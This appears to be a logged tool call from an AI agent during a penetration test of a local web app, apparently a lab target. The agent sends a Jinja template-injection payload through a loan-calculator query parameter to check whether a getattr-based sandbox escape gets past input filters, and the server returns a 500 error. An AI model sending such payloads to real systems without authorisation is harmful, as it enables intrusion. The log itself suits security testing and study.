# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: probe_getattr_no_dot
- **Call ID**: 3JD3KO8iWw3F3xHyOQO9qeZKNtU

## Parameters

Parameter generation took **5.90s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_getattr_no_dot",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(getattr(request,'path'))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  },
  "call_expectations": "~3s, if 'not a number' then getattr+quotes pass filter (sandbox escape via getattr chain is viable); if 'forbidden characters' then getattr or quotes-in-func-call syntax is blocked"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(getattr(request,'path'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (350 bytes):
GET /total_loan_payments?principal=%7B%25print%28getattr%28request%2C%27path%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 92ns, connect: 418.899µs, server: 11.589612ms, total: 12.511681ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:350] saved to /home/djx/yakit-projects/temp/http-request-1683554749.txt
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-4119441988.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 02:55:56 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
